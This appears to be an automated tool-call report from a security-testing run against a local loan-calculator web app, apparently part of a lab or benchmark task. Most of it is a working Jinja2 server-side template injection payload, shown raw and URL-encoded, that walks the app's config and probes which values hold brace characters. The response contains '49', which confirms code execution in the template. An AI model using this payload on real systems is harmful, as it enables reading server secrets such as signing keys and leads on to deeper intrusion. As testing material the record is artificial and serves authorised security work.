# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_char_after_brace_in_confi
- **Call ID**: 3JDEPyb2vgwMJNYiJVBFVC856wG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%for k in config%}{%if ('{' in ((('%(' + k + ')s') % config) ~ '')) and ('}' in ((('%(' + k + ')s') % config) ~ ''))%}{%if '{0' in (('%(' + k + ')s') % config) ~ ''%}{%print(1)%}{%endif%}{%if '{1' in (('%(' + k + ')s') % config) ~ ''%}{%print(2)%}{%endif%}{%if '{2' in (('%(' + k + ')s') % config) ~ ''%}{%print(3)%}{%endif%}{%if '{3' in (('%(' + k + ')s') % config) ~ ''%}{%print(4)%}{%endif%}{%if '{4' in (('%(' + k + ')s') % config) ~ ''%}{%print(5)%}{%endif%}{%if '{5' in (('%(' + k + ')s') % config) ~ ''%}{%print(6)%}{%endif%}{%if '{6' in (('%(' + k + ')s') % config) ~ ''%}{%print(7)%}{%endif%}{%if '{7' in (('%(' + k + ')s') % config) ~ ''%}{%print(8)%}{%endif%}{%if '{8' in (('%(' + k + ')s') % config) ~ ''%}{%print(9)%}{%endif%}{%if '{9' in (('%(' + k + ')s') % config) ~ ''%}{%print(11)%}{%endif%}{%if '{a' in (('%(' + k + ')s') % config) ~ ''%}{%print(12)%}{%endif%}{%if '{b' in (('%(' + k + ')s') % config) ~ ''%}{%print(13)%}{%endif%}{%if '{c' in (('%(' + k + ')s') % config) ~ ''%}{%print(14)%}{%endif%}{%if '{d' in (('%(' + k + ')s') % config) ~ ''%}{%print(15)%}{%endif%}{%if '{e' in (('%(' + k + ')s') % config) ~ ''%}{%print(16)%}{%endif%}{%if '{f' in (('%(' + k + ')s') % config) ~ ''%}{%print(17)%}{%endif%}{%if '{g' in (('%(' + k + ')s') % config) ~ ''%}{%print(18)%}{%endif%}{%if '{s' in (('%(' + k + ')s') % config) ~ ''%}{%print(19)%}{%endif%}{%endif%}{%endfor%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (3023 bytes):
GET /total_loan_payments?principal=%7B%25for+k+in+config%25%7D%7B%25if+%28%27%7B%27+in+%28%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%29%29+and+%28%27%7D%27+in+%28%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%29%29%25%7D%7B%25if+%27%7B0%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B1%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B2%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B3%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B4%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B5%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B6%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B7%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B8%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7B9%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2811%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Ba%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2812%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Bb%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2813%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Bc%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2814%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Bd%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2815%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Be%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2816%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Bf%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2817%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Bg%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2818%29%25%7D%7B%25endif%25%7D%7B%25if+%27%7Bs%27+in+%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25print%2819%29%25%7D%7B%25endif%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 101ns, connect: 192.388µs, server: 31.012404ms, total: 32.19663ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-875940963.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:26:59 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
